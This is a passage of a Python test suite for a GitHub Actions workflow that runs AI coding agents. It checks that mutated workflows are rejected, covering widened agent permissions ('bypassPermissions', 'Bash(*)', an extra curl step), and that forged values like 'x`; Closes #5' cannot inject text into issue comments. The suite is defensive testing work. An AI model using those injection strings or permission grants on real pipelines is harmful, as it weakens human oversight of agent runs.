                    "if os.environ.get('STUB_REFUSE'):\n"
                    "    open(os.environ['GITHUB_OUTPUT'], 'a').write('problem=refused by the stub\\n')\n"
                    "    sys.exit(1)\n")
            (t / "rt/guards/agent-migration-check").write_text(stub)
            env = {"PATH": tool_path("python3"), "RUNNER_TEMP": str(t / "rt"), "PARENT": "refs/remotes/origin/main",
                   "BASE": "main", "STUB_LOG": str(t / "log"), "GITHUB_OUTPUT": str(t / "out")}
            result = run_bash(run, tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual((t / "log").read_text(),
                             "%s/agent.idx refs/remotes/origin/main refs/remotes/origin/main" % (t / "rt"))
            result = run_bash(run, tmp, dict(env, STUB_REFUSE="1"))
            self.assertNotEqual(result.returncode, 0)
            self.assertEqual((t / "out").read_text(), "problem=refused by the stub\n")


class Report(Checker):
    """The real report step, with a fake gh."""

    def run_report(self, expect_status=0, gh=FAKE_GH, **env_values):
        report = BASE["jobs"]["report"]["steps"][0]
        # The step's literal values (the models by role); every expression is
        # the test's to set.
        literal = {k: str(v) for k, v in (report.get("env") or {}).items() if "${{" not in str(v)}
        with tempfile.TemporaryDirectory() as tmp:
            calls = Path(tmp) / "calls"
            env = {**literal, "PATH": os.defpath, "GH_CALLS": str(calls), "ISSUE_NUMBER": "7",
                   "RUN_URL": "https://example.invalid/run", "CONTRACT_PROBLEM": "",
                   "COLLECT_PROBLEM": "", "PUBLISH_PROBLEM": "", "PR_URL": "", "PICK_PROBLEM": "",
                   "RESERVE": "", "FALLBACK": "", "RUNTIME": "claude", "MODEL": "", "EPIC": "false",
                   "LOTS": "", "FINISHED": "true", "MODEL_OUTCOME": "success", "STOP_REASON": "",
                   "CI": "observed", "APP_WARNING": "",
                   # Review before publish as a full run leaves it: both
                   # reviewers, one referee cycle, the gate passed.
                   "CYCLES": "1", "SYNTHESIS_RESULT": "success", "REVIEW_DEGRADED": "false",
                   "REVIEW_DRAFT": "false", "REVIEWERS": "opus,openrouter", "REFEREED": "1", "GATED": "passed",
                   # The model route's `implementer` step chose for an issue
                   # owing no RED run: the dev model.
                   "IMPLEMENTER_MODEL": str(BASE["jobs"]["route"]["env"]["AGENT_DEV_MODEL"]),
                   **env_values}
            result = run_bash(report["run"], tmp, env, prefix=gh)
            self.assertEqual(result.returncode, expect_status, result.stderr)
            return calls.read_text().replace("\0", " ")

    def test_report_names_each_role_and_its_model(self):
        for epic, runtime in (("false", "claude"), ("true", "claude"), ("false", "openrouter")):
            with self.subTest(epic=epic, runtime=runtime):
                calls = self.run_report(PR_URL="https://example.invalid/pr/1", EPIC=epic, RUNTIME=runtime,
                                        MODEL="openai/gpt-5.3-codex", LOTS="1 2")
                self.assertNotIn("pinned in the workflow", calls)
                self.assertIn("reviewed before publish on `claude-opus-5-5`", calls)
                self.assertIn("refereed and fixed on `claude-opus-5-5`", calls)
                if runtime == "claude":
                    self.assertIn("built on `claude-sonnet-5-5`", calls)
                if epic == "true":
                    self.assertIn("integrated and lot-reviewed on `claude-opus-5-5`", calls)
                    self.assertIn("a lot that owes a RED run briefed to `claude-opus-5-5`", calls)

    def test_report_names_a_contract_refusal_and_spends_nothing(self):
        calls = self.run_report(CONTRACT_PROBLEM="the issue has no `## Tests to land` section")
        self.assertIn("Not implemented: the issue has no `## Tests to land` section. This is checked "
                      "before the model is invoked, so no model time was spent.", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_names_the_pick_refusal_without_claiming_a_probe(self):
        for problem in ("no usable subscription token: slot 1 exhausted (429)",
                        "no usable subscription token: slot 1 malformed (not sent)"):
            with self.subTest(problem=problem):
                calls = self.run_report(PICK_PROBLEM=problem)
                self.assertIn("Not implemented: " + problem + ".", calls)
                self.assertIn("No subscription token could be used", calls)
                said = calls.replace(problem, "")
                self.assertNotIn("probe", said)
                self.assertNotIn("no model time was spent", calls)
                self.assertIn("--remove-label agent:go", calls)

    def test_report_names_collects_and_publishs_refusals_apart(self):
        calls = self.run_report(COLLECT_PROBLEM="the agent produced no change")
        self.assertIn("Not implemented: the agent produced no change. The model had already run", calls)
        self.assertIn("nothing was published", calls)
        calls = self.run_report(PUBLISH_PROBLEM="2 agent pull requests are already open")
        self.assertIn("spent model time and published nothing", calls)

    def test_report_flags_a_reserve_or_fallback_token(self):
        calls = self.run_report(PR_URL="https://example.invalid/pr/1", RESERVE="true")
        self.assertIn("Implemented: https://example.invalid/pr/1", calls)
        self.assertIn("already in its reserve — see the run summary: https://example.invalid/run", calls)
        # The threshold lives in the picker; a number here is a second copy.
        self.assertNotIn("80", calls)
        calls = self.run_report(PR_URL="https://example.invalid/pr/1", FALLBACK="true")
        self.assertIn("picked unprobed", calls)
        calls = self.run_report(FALLBACK="true")
        self.assertIn("The agent run failed. Log: https://example.invalid/run", calls)
        self.assertIn("picked unprobed", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_repeats_what_the_readiness_check_could_not_read(self):
        warning = "the `agent-lane` environment could not be read with route's token"
        for extra in ({"PR_URL": "https://example.invalid/pr/1"}, {"PUBLISH_PROBLEM": "x"}, {}):
            with self.subTest(**extra):
                self.assertIn("Not checked before the run: " + warning + ".",
                              self.run_report(APP_WARNING=warning, **extra))
                self.assertNotIn("Not checked before the run", self.run_report(APP_WARNING="", **extra))

    def test_report_on_an_ordinary_token_says_nothing_of_a_reserve(self):
        for extra in ({"PR_URL": "https://example.invalid/pr/1"}, {}):
            with self.subTest(**extra):
                calls = self.run_report(RESERVE="false", FALLBACK="false", **extra)
                self.assertNotIn("reserve", calls)
                self.assertNotIn("unprobed", calls)

    def test_report_says_which_implementer_ran(self):
        calls = self.run_report(PR_URL="https://pr", RUNTIME="openrouter", MODEL="openai/gpt-5.3-codex")
        self.assertIn("OpenCode 1.18.33 through OpenRouter, model `openai/gpt-5.3-codex`, and opened "
                      "as a draft", calls)
        calls = self.run_report(PR_URL="https://pr", EPIC="true", LOTS="12 13")
        self.assertIn("one per lot (12 13)", calls)

    def test_report_says_an_unfinished_run_did_not_finish_and_links_the_draft(self):
        calls = self.run_report(PR_URL="https://pr/7", FINISHED="false", MODEL_OUTCOME="failure",
                                STOP_REASON="error_max_turns")
        self.assertIn("Not finished: the model step ended `failure`, result `error_max_turns`", calls)
        self.assertIn("salvaged as a draft, https://pr/7", calls)
        self.assertIn("nothing in it should be trusted as complete, and it closes nothing", calls)
        self.assertIn("close the draft first, then re-apply the label: the lane refuses an issue whose "
                      "agent pull request is still open", calls)
        self.assertNotIn("re-apply it to build again from the start", calls)
        self.assertIn("--remove-label agent:go", calls)
        self.assertNotIn("Implemented:", calls)
        # A stop reason read off a file the model's code could rewrite reaches
        # the issue only as a lowercase word.
        for forged in ("x`; Closes #5", "Error_max_turns", "error max", "error\nCloses #5"):
            with self.subTest(forged=forged):
                calls = self.run_report(PR_URL="https://pr/7", FINISHED="false", MODEL_OUTCOME="failure",
                                        STOP_REASON=forged)
                self.assertNotIn("Closes #5", calls)
                self.assertNotIn(forged, calls)
                self.assertIn("with no result recorded", calls)
        calls = self.run_report(COLLECT_PROBLEM="the agent produced no change", FINISHED="false",
                                MODEL_OUTCOME="failure")
        self.assertIn("Not implemented: the agent produced no change.", calls)
        self.assertIn("The run did not finish: the model step ended `failure`", calls)

    def test_report_says_a_run_finished_past_its_cap_is_implemented(self):
        """`finished` true although the model step failed: implemented, and
        the comment says why the run shows red. The allow case beside it: a
        plain finished run says nothing of it."""
        calls = self.run_report(PR_URL="https://pr/7", FINISHED="true", MODEL_OUTCOME="failure",
                                STOP_REASON="success")
        self.assertIn("Implemented: https://pr/7", calls)
        self.assertIn("Its model step ended `failure` although the run's own result read `success`", calls)
        self.assertNotIn("Not finished", calls)
        self.assertIn("--remove-label agent:go", calls)
        calls = self.run_report(PR_URL="https://pr/7")
        self.assertIn("Implemented: https://pr/7", calls)
        self.assertNotIn("although the run's own result", calls)
        # The draft is `finished`'s word, never the outcome read again.
        calls = self.run_report(PR_URL="https://pr/7", FINISHED="false", MODEL_OUTCOME="success")
        self.assertIn("Not finished", calls)

    def test_report_says_whether_the_checks_were_observed(self):
        calls = self.run_report(PR_URL="https://pr/7")
        self.assertIn("Implemented: https://pr/7", calls)
        self.assertIn("Its checks started on the pull request", calls)
        # Removed on a published run too, or a re-label starts nothing (a
        # downstream-project epic kept it after a published run), and before the
        # comment, so a comment that fails cannot keep it.
        self.assertIn("--remove-label agent:go", calls)
        self.assertLess(calls.index("--remove-label agent:go"), calls.index("issue comment"))
        # route refuses a re-label while the pull request is open, so the
        # comment never promises that re-applying alone starts a run.
        self.assertIn("refuses a re-label of this issue, so merge or close it before re-applying it", calls)
        self.assertNotIn("starts a new run", calls)
        calls = self.run_report(PR_URL="https://pr/7", EPIC="true", LOTS="2")
        self.assertIn("builds the lots this run left once this pull request is finished and not a draft", calls)
        self.assertIn("so first settle it and mark it ready (`gh pr ready`), or merge or close it", calls)
        self.assertLess(calls.index("--remove-label agent:go"), calls.index("issue comment"))
        # verify-ci's three answers, and none at all when it did not run.
        for ci, said in (("held", "Its checks are held for approval"),
                         ("unobserved", "no `pull_request` run of gate.yml was observed"),
                         # verify-ci did not run: no observation was made, so
                         # the comment must not read as a verdict on CI.
                         ("", "Whether its checks started was not checked")):
            with self.subTest(ci=ci):
                calls = self.run_report(PR_URL="https://pr/7", CI=ci)
                self.assertIn("Implemented: https://pr/7", calls)
                self.assertIn(said, calls)
                self.assertNotIn("Approve workflows to run", calls)
                self.assertNotIn("by dispatch", calls)
                if ci == "":
                    self.assertNotIn("was observed", calls)

    def test_report_words_the_review_from_what_ran_on_what_is_published(self):
        """Each clause is said only of a step that ran on what is published,
        read off the synthesis' REVIEWERS, REFEREED and GATED — never off the
        configuration: a salvaged, degraded or fallen-back run says less."""
        for env, said, unsaid in (
                ({}, ("reviewed before publish on `claude-opus-5-5` and by a model of another family through "
                      "OpenRouter", "1 cycle(s) of fixes are in what is published",
                      "passed the gate as gate.yml runs it"), ("FAILED", "not gated", "no referee")),
                ({"REVIEWERS": "opus"}, ("reviewed before publish on `claude-opus-5-5`, then",),
                 ("through OpenRouter",)),
                ({"REVIEWERS": "openrouter"}, ("reviewed before publish only by a model of another family",), ()),
                ({"REVIEWERS": "", "REFEREED": "0", "GATED": "skipped"},
                 ("not reviewed before publish: no review step finished", "with no referee's fix in what is published",
                  "it was not gated before publish"), ("refereed and fixed", "passed the gate")),
                ({"REFEREED": "3"}, ("3 cycle(s) of fixes",), ()),
                ({"REFEREED": "0", "CYCLES": "0"}, ("with no referee (AGENT_REVIEW_MAX_CYCLES is 0)",),
                 ("refereed and fixed",)),
                ({"REFEREED": "", "CYCLES": "2"}, ("with no referee's fix in what is published",),
                 ("refereed and fixed",)),
                ({"GATED": "failed"}, ("it FAILED the gate as gate.yml runs it",), ("passed the gate",)),
                ({"GATED": ""}, ("it was not gated before publish",), ("passed the gate",)),
                # Forged or garbled values say nothing they name.
                ({"REVIEWERS": "opus,openrouter; Closes #5", "REFEREED": "1 x", "GATED": "passed!"},
                 ("not reviewed before publish", "it was not gated before publish"),
                 ("Closes #5", "refereed and fixed", "passed the gate")),
                ({"SYNTHESIS_RESULT": "failure"}, (), ("the synthesis comment on the pull request says",))):
            with self.subTest(**env):
                calls = self.run_report(PR_URL="https://pr/7", **env)
                for words in said:
                    self.assertIn(words, calls)
                for words in unsaid:
                    self.assertNotIn(words, calls)

    def test_report_says_why_the_review_made_a_draft(self):
        calls = self.run_report(PR_URL="https://pr/7", REVIEW_DEGRADED="true", REVIEW_DRAFT="true")
        self.assertIn("It is a draft because the review before publish was degraded", calls)
        calls = self.run_report(PR_URL="https://pr/7", REVIEW_DRAFT="true")
        self.assertIn("It is a draft because the review left a finding to a human", calls)
        calls = self.run_report(PR_URL="https://pr/7")
        self.assertNotIn("It is a draft because", calls)
        calls = self.run_report(SYNTHESIS_RESULT="failure")
        self.assertIn("the synthesis job failed — so nothing was pushed", calls)
        self.assertIn("--remove-label agent:go", calls)

    def test_report_names_a_body_refusal_after_the_model(self):
        calls = self.run_report(PUBLISH_PROBLEM="the implementer wrote no pull request body, so none is composed")
        self.assertIn("Not implemented: the implementer wrote no pull request body, so none is composed. "
                      "The model had already run", calls)
        self.assertIn("--remove-label agent:go", calls)

    UNLABEL = "unlabel\n"
    # A gh whose label removal fails (a 5xx, a rate limit), every other call
    # recorded and succeeding as FAKE_GH's do.
    FAILING_EDIT_GH = """gh() { printf '%s\\0' "$@" >> "$GH_CALLS"; printf '\\n' >> "$GH_CALLS"; [ "$1 $2" != "issue edit" ]; }
export -f gh
"""

    def test_report_comments_when_the_label_removal_fails_then_fails(self):
        """Under `bash -e` a failed removal aborted before the comment, so a
        refusal's only explanation was lost: the comment still goes out,
        saying the label was kept, and the job then fails. The allow case: a
        removal that succeeds says it was removed and exits 0."""
        for extra in ({"PR_URL": "https://pr/7"}, {"PR_URL": "https://pr/7", "FINISHED": "false",
                                                    "MODEL_OUTCOME": "failure"},
                      {"CONTRACT_PROBLEM": "the issue has no `## Tests to land` section"}):
            with self.subTest(**extra):
                calls = self.run_report(expect_status=1, gh=self.FAILING_EDIT_GH, **extra)
                self.assertIn("issue comment", calls)
                self.assertIn("label could NOT be removed", calls)
                self.assertNotIn("label has been removed", calls)
                self.assertLess(calls.index("--remove-label agent:go"), calls.index("issue comment"))
                calls = self.run_report(**extra)
                self.assertIn("label has been removed", calls)
                self.assertNotIn("could NOT be removed", calls)

    def test_report_refuses_a_failed_removal_that_passes_or_aborts(self):
        def unguarded(w):
            st = w["jobs"]["report"]["steps"][0]
            self.assertIn('[ -z "$label_kept" ] || exit 1\n', st["run"])
            st["run"] = st["run"].replace('[ -z "$label_kept" ] || exit 1\n', "", 1)

        def fatal_removal(w):
            st = w["jobs"]["report"]["steps"][0]
            old = "if gh issue edit \"$ISSUE_NUMBER\" --remove-label 'agent:go'; then"
            self.assertIn(old, st["run"])
            st["run"] = st["run"].replace(old, "gh issue edit \"$ISSUE_NUMBER\" --remove-label 'agent:go'\n"
                                                    "if true; then")

        def removal_always_said(w):
            st = w["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace("label_kept=true\n", "label_kept=true\nlabel_note=removed\n", 1)

        self.cases(((unguarded, "report removes `agent:go` on every way out"),
                    (fatal_removal, "report removes `agent:go` on every way out"),
                    (removal_always_said, "report removes `agent:go` on every way out")))

    def report_mutant(self, old, new):
        workflow = copy.deepcopy(BASE)
        report = workflow["jobs"]["report"]["steps"][0]
        self.assertEqual(report["run"].count(old), 1, old)
        report["run"] = report["run"].replace(old, new)
        return workflow

    def test_report_refuses_a_published_run_that_keeps_the_label(self):
        """A downstream-project epic kept `agent:go` after a published run, and its
        re-label started nothing: the Implemented branch commented and exited
        without removing it."""
        published = "  " + self.UNLABEL + '  gh issue comment "$ISSUE_NUMBER" --body \\\n    "Implemented:'
        workflow = self.report_mutant(published, '  gh issue comment "$ISSUE_NUMBER" --body \\\n    "Implemented:')
        self.assert_fails_with(workflow, "report removes `agent:go` on every way out")

    def test_report_refuses_a_removal_after_the_comment(self):
        """Under `bash -e` a comment that fails (a 5xx, a rate limit) would
        abort before a removal written after it."""
        last = self.UNLABEL + 'gh issue comment "$ISSUE_NUMBER" --body "$body'
        workflow = self.report_mutant(last, 'gh issue comment "$ISSUE_NUMBER" --body "$body')
        workflow["jobs"]["report"]["steps"][0]["run"] += self.UNLABEL
        self.assert_fails_with(workflow, "report removes `agent:go` on every way out")

    def test_report_refuses_an_exit_the_walk_cannot_see(self):
        for inline in ('[ -n "$RUN_URL" ] || exit 0\n',
                       'case "$CI" in skip) exit 0 ;; esac\n'):
            with self.subTest(inline=inline):
                workflow = self.report_mutant('unfinished_note=""\n', 'unfinished_note=""\n' + inline)
                self.assert_fails_with(workflow, "report removes `agent:go` on every way out")

    def test_report_mutants_are_rejected(self):
        def no_pick(wf):
            wf["jobs"]["report"]["if"] = wf["jobs"]["report"]["if"].replace(
                " || needs.route.outputs.pick_problem != ''", "")

        def folded(wf):
            env = wf["jobs"]["report"]["steps"][0]["env"]
            env["CONTRACT_PROBLEM"] = env["CONTRACT_PROBLEM"].replace(
                " }}", " || needs.agent.outputs.collect_problem }}")

        def no_lots(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["PUBLISH_PROBLEM"] = "${{ needs.publish.outputs.problem }}"

        def no_body(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["PUBLISH_PROBLEM"] = \
                "${{ needs.lots.outputs.problem || needs.publish.outputs.problem }}"

        def outcome_from_conclusion(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["MODEL_OUTCOME"] = "${{ needs.agent.result }}"

        def finished_from_one(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["FINISHED"] = "${{ needs.agent.outputs.finished }}"

        def unfinished_off_the_outcome(wf):
            st = wf["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace('if [ -n "$PR_URL" ] && [ "$FINISHED" != "true" ]; then',
                                          'if [ -n "$PR_URL" ] && [ "$MODEL_OUTCOME" != "success" ]; then', 1)

        def past_cap_unsaid(wf):
            st = wf["jobs"]["report"]["steps"][0]
            st["run"] = "\n".join(ln for ln in st["run"].split("\n")
                                  if not ln.strip().startswith('past_cap_note=" Its model step'))

        def checks_assumed(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["CI"] = "observed"

        def dispatch_heard(wf):
            env = wf["jobs"]["report"]["steps"][0]["env"]
            env["CHECKS_RESULT"] = "${{ needs.verify-ci.result }}"

        def unreduced(wf):
            st = wf["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace('*[!abcdefghijklmnopqrstuvwxyz_]*) STOP_REASON="" ;;', "x) ;;")

        def deaf_to_checks(wf):
            wf["jobs"]["report"]["needs"] = [n for n in wf["jobs"]["report"]["needs"] if n != "verify-ci"]

        def no_fallback(wf):
            del wf["jobs"]["report"]["steps"][0]["env"]["FALLBACK"]

        def checkout(wf):
            wf["jobs"]["report"]["steps"].insert(0, {"uses": BASE["jobs"]["agent"]["steps"][0]["uses"]})

        def what_ran_from_the_configuration(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["REFEREED"] = "${{ needs.route.outputs.cycles }}"

        def reviewers_from_the_gate(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["REVIEWERS"] = "${{ needs.final-verify.outputs.gate }}"

        def gated_unheard(wf):
            del wf["jobs"]["report"]["steps"][0]["env"]["GATED"]

        def worded_off_the_cycles(wf):
            st = wf["jobs"]["report"]["steps"][0]
            st["run"] = st["run"].replace('case "$REFEREED" in', 'case "$CYCLES" in', 1)

        def deaf_to_the_synthesis(wf):
            wf["jobs"]["report"]["needs"] = [n for n in wf["jobs"]["report"]["needs"] if n != "synthesis"]

        def draft_from_the_configuration(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["REVIEW_DRAFT"] = "false"

        self.cases(((no_pick, "a pick refusal included"),
                    (folded, "report reads CONTRACT_PROBLEM from exactly"),
                    (no_lots, "report reads PUBLISH_PROBLEM from exactly"),
                    (no_body, "report reads PUBLISH_PROBLEM from exactly"),
                    (outcome_from_conclusion, "report reads MODEL_OUTCOME from exactly"),
                    (finished_from_one, "report reads FINISHED from exactly"),
                    (unfinished_off_the_outcome, "report words a run unfinished exactly when"),
                    (past_cap_unsaid, "says when a finished run's step failed"),
                    (checks_assumed, "report reads CI from exactly"),
                    (dispatch_heard, "report hears verify-ci's answer, not a dispatch's result"),
                    (unreduced, "report reduces the stop reason to a lowercase word"),
                    (deaf_to_checks, "job `report` hears route, every implementer"),
                    (no_fallback, "report reads FALLBACK from exactly"),
                    (checkout, "job `report` runs no action"),
                    (what_ran_from_the_configuration, "report reads REFEREED from exactly"),
                    (reviewers_from_the_gate, "report reads REVIEWERS from exactly"),
                    (gated_unheard, "report reads GATED from exactly"),
                    (worded_off_the_cycles, "report words what was reviewed, refereed and gated"),
                    (deaf_to_the_synthesis, "job `report` hears route, every implementer"),
                    (draft_from_the_configuration, "report reads REVIEW_DRAFT from exactly")))


class Pick(Checker):
    """The token pick: once, in route, by the tested script."""

    def test_the_pick_moved_weakened_or_replaced_is_rejected(self):
        def ignorable(wf):
            step(wf, "route", "pick")["continue-on-error"] = True

        def missing(wf):
            wf["jobs"]["route"]["steps"] = [s for s in job_steps(wf, "route") if s.get("id") != "pick"]

        def inline(wf):
            step(wf, "route", "pick")["run"] = "bash .github/agent-gate-ready"

        def wrong_slot(wf):
            step(wf, "route", "pick")["env"]["SLOT2_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN_3 }}"

        def extra_secret(wf):
            step(wf, "route", "pick")["env"]["ROUTER_KEY"] = "${{ secrets.OPENROUTER_API_KEY }}"

        def key_path(wf):
            step(wf, "route", "pick")["if"] = "steps.configured.outputs.ready == 'true'"

        # The runtime decides which models a run requires: missing, or fixed
        # to `claude`, the OpenRouter runtime would be probed on a dev model
        # it never runs, and a slot exhausted only there refused for nothing.
        def no_runtime(wf):
            del step(wf, "route", "pick")["env"]["AGENT_RUNTIME"]

        def fixed_runtime(wf):
            step(wf, "route", "pick")["env"]["AGENT_RUNTIME"] = "claude"

        self.cases(((ignorable, "a refusal stops route"), (missing, "in that order"),
                    (inline, "picked by the tested script"), (wrong_slot, "each from its own secret"),
                    (extra_secret, "token slots in its pick step"), (key_path, "never on the key path"),
                    (no_runtime, "and the runtime route selected"),
                    (fixed_runtime, "and the runtime route selected")))

    def test_model_pin_drift_is_rejected(self):
        def args_of(wf, job, old, new):
            st = claude_step(wf, job)
            self.assertIn(old, st["with"]["claude_args"])
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(old, new)

        def drop_model_arg(wf):
            claude_step(wf, "agent")["with"]["claude_args"] = "--max-turns 300"

        def second_model_arg(wf):
            claude_step(wf, "review-c2")["with"]["claude_args"] += " --model claude-haiku-4-5"

        def literal_model(wf):
            args_of(wf, "agent-epic", "--model ${{ env.AGENT_REVIEW_MODEL }}", "--model claude-opus-5-5")

        def drop_route_dev(wf):
            del wf["jobs"]["route"]["env"]["AGENT_DEV_MODEL"]

        def drop_route_review(wf):
            del wf["jobs"]["route"]["env"]["AGENT_REVIEW_MODEL"]

        def review_other_model(wf):
            wf["jobs"]["review-conflict"]["env"]["AGENT_REVIEW_MODEL"] = "claude-haiku-4-5"

        def referee_other_model(wf):
            wf["jobs"]["referee-c2"]["env"]["AGENT_REVIEW_MODEL"] = "claude-haiku-4-5"

        def agent_other_model(wf):
            wf["jobs"]["agent"]["env"]["AGENT_DEV_MODEL"] = "claude-sonnet-4-5"

        def epic_dev_drift(wf):
            wf["jobs"]["agent-epic"]["env"]["AGENT_DEV_MODEL"] = "claude-sonnet-4-5"

        def leftover_one_model(wf):
            wf["jobs"]["review-c1"]["env"]["AGENT_MODEL"] = "claude-opus-5-5"

        # Sonnet builds; Opus reviews and integrates. Each Claude step moved to
        # the other role's model is a regression, though both are probed.
        def agent_on_review(wf):
            args_of(wf, "agent", "--model ${{ needs.route.outputs.implementer_model }}",
                    "--model ${{ env.AGENT_REVIEW_MODEL }}")

        # `agent` back on the job env's dev model: right on most runs, and
        # wrong on exactly the runs owing a RED run.
        def agent_on_dev(wf):
            args_of(wf, "agent", "--model ${{ needs.route.outputs.implementer_model }}",
                    "--model ${{ env.AGENT_DEV_MODEL }}")

        def orchestrator_on_dev(wf):
            args_of(wf, "agent-epic", "--model ${{ env.AGENT_REVIEW_MODEL }}",
                    "--model ${{ env.AGENT_DEV_MODEL }}")

        def review_on_dev(wf):
            args_of(wf, "review-c3", "--model ${{ env.AGENT_REVIEW_MODEL }}", "--model ${{ env.AGENT_DEV_MODEL }}")

        def referee_on_dev(wf):
            args_of(wf, "referee-c1", "--model ${{ env.AGENT_REVIEW_MODEL }}", "--model ${{ env.AGENT_DEV_MODEL }}")

        def resolution_on_dev(wf):
            args_of(wf, "conflict-resolve", "--model ${{ env.AGENT_REVIEW_MODEL }}",
                    "--model ${{ env.AGENT_DEV_MODEL }}")

        # Every role literal exchanged at once, so each copy still agrees with
        # route: what refuses it is which family each role is.
        def swapped(wf):
            raw = yaml.safe_dump(wf).replace("claude-sonnet-5-5", "@@").replace(
                "claude-opus-5-5", "claude-sonnet-5-5").replace("@@", "claude-opus-5-5")
            wf.clear()
            wf.update(yaml.safe_load(raw))

        def report_drift(wf):
            wf["jobs"]["report"]["steps"][0]["env"]["REVIEW_MODEL"] = "claude-sonnet-5-5"

        def report_unnamed(wf):
            del wf["jobs"]["report"]["steps"][0]["env"]["DEV_MODEL"]

        self.cases(((drop_model_arg, "the Claude step in `agent` runs its role's model"),
                    (second_model_arg, "the Claude step in `review-c2` runs its role's model"),
                    (literal_model, "the Claude step in `agent-epic` runs its role's model"),
                    (drop_route_dev, "route pins AGENT_DEV_MODEL"),
                    (drop_route_review, "route pins AGENT_REVIEW_MODEL"),
                    (review_other_model, "job `review-conflict` carries its role's models"),
                    (referee_other_model, "job `referee-c2` carries its role's models"),
                    (agent_other_model, "job `agent` carries its role's models"),
                    (epic_dev_drift, "job `agent-epic` carries its role's models"),
                    (leftover_one_model, "job `review-c1` carries its role's models"),
                    (agent_on_review, "the Claude step in `agent` runs its role's model"),
                    (agent_on_dev, "the Claude step in `agent` runs its role's model"),
                    (orchestrator_on_dev, "the Claude step in `agent-epic` runs its role's model"),
                    (review_on_dev, "the Claude step in `review-c3` runs its role's model"),
                    (referee_on_dev, "the Claude step in `referee-c1` runs its role's model"),
                    (resolution_on_dev, "the Claude step in `conflict-resolve` runs its role's model"),
                    (swapped, "the pick's dev model is a Sonnet model"),
                    (swapped, "the pick's review model is an Opus model"),
                    (report_drift, "report names the models the pick names"),
                    (report_unnamed, "report names the models the pick names")))

    def test_warmup_mutants_are_rejected(self):
        def job(wf):
            return wf["jobs"]["warmup"]

        def run_step(wf):
            return next(s for s in job(wf)["steps"] if "run" in s)

        def checkout(wf):
            return next(s for s in job(wf)["steps"] if "uses" in s)

        def add_trigger(wf):
            wf[True if True in wf else "on"]["push"] = None

        def add_model(wf):
            job(wf)["steps"].append({"uses": "anthropics/claude-code-action@"
                                     "8ce9314fa9a404564fa7e954cd84f25bcba2b829"})

        def grant_write(wf):
            job(wf)["permissions"]["contents"] = "write"

        def second_job(wf):
            wf["jobs"]["other"] = {"runs-on": "ubuntu-latest", "timeout-minutes": 1, "steps": [{"run": "true"}]}

        def choose_instead(wf):
            run_step(wf)["run"] = "bash .github/agent-pick-token"

        def extra_run(wf):
            job(wf)["steps"].append({"run": "curl https://example.invalid"})

        def persist(wf):
            del checkout(wf)["with"]["persist-credentials"]

        def other_sha(wf):
            checkout(wf)["uses"] = "actions/checkout@" + "0" * 40

        def arbitrary_secret(wf):
            run_step(wf)["env"]["SLOT1_TOKEN"] = "${{ secrets.AGENT_PAT }}"

        def swapped_slot(wf):
            run_step(wf)["env"]["SLOT4_TOKEN"] = "${{ secrets.CLAUDE_CODE_OAUTH_TOKEN }}"

        def no_timeout(wf):
            del job(wf)["timeout-minutes"]

        def top_permissions(wf):
            wf["permissions"] = {"contents": "read"}

        def other_model(wf):
            job(wf)["env"]["AGENT_DEV_MODEL"] = "claude-opus-5-5"

        def one_model(wf):
            del job(wf)["env"]["AGENT_DEV_MODEL"]

        def openrouter_runtime(wf):
            job(wf)["env"]["AGENT_RUNTIME"] = "openrouter"

        def old_time(wf):
            job(wf)["timeout-minutes"] = 5

        cases = ((add_trigger, "`schedule` and `workflow_dispatch` only"),
                 (add_model, "never invokes the model action"),
                 (grant_write, "holds exactly contents: read, and no write permission"),
                 (second_job, "exactly one job"),
                 (choose_instead, "runs exactly `bash .github/agent-pick-token --probe-only`"),
                 (extra_run, "and nothing else"),
                 (persist, "persist-credentials: false"),
                 (other_sha, "pinned to the SHA agent-implement.yml uses"),
                 (arbitrary_secret, "not an arbitrary one"),
                 (swapped_slot, "each from its own secret"),
                 (no_timeout, "every job declares a timeout"),
                 (top_permissions, "agent-warmup.yml declares `permissions: {}`"),
                 (other_model, "probes the two models the lane runs"),
                 (one_model, "handed the two models and the runtime"),
                 (openrouter_runtime, "probes as the claude runtime"),
                 (old_time, "has 10 minutes for four slots on two models"))
        for mutate, expect in cases:
            with self.subTest(mutation=mutate.__name__):
                warm = copy.deepcopy(WARM)
                mutate(warm)
                self.assert_fails_with(BASE, expect, warmup=warm)


class GrantRegressions(Checker):
    """The model's grant, the scrub that would cancel it, and the flags."""

    def with_args(self, job, args):
        return mutated(lambda wf: claude_step(wf, job)["with"].__setitem__("claude_args", args))

    def test_claude_args_mutants_are_rejected(self):
        base = claude_step(BASE, "agent")["with"]["claude_args"]
        for args, expect in ((base.replace("--permission-mode acceptEdits", ""), "permission mode"),
                             (base + " --permission-mode bypassPermissions", "permission mode is acceptEdits"),
                             (base + " --permission-mode bypassPermissions", "never given --permission-mode"),
                             (base + " --permission-mode=default", "permission mode is acceptEdits"),
                             (base + ' --allowedTools "Write"', "grants a write tool"),
                             (base + " --allowed-tools edit", "grants a write tool"),
                             (base + " --fallback-model x", "passes no `--fallback-model`"),
                             (base.replace("--max-turns 300", "--max-turns 400"), "`--max-turns` in `agent` is 300"),
                             # The implementer back at 150, where a downstream-project
                             # referee ended at 151, or one past 300.
                             (base.replace("--max-turns 300", "--max-turns 150"), "`--max-turns` in `agent` is 300"),
                             (base.replace("--max-turns 300", "--max-turns 301"), "`--max-turns` in `agent` is 300"),
                             (base + " --allowedTools Bash", "not on the exact list"),
                             (base + ' --allowedTools "Bash(*)"', "not on the exact list"),
                             (base + ' --allowedTools "Bash(:*)"', "not on the exact list"),
                             (base + " --allowedTools=WebFetch", "not on the exact list"),
                             (base + ' --allowedTools "mcp__x__y"', "not on the exact list"),
                             (base + " --add-dir /home/runner/work/_temp", "passes only"),
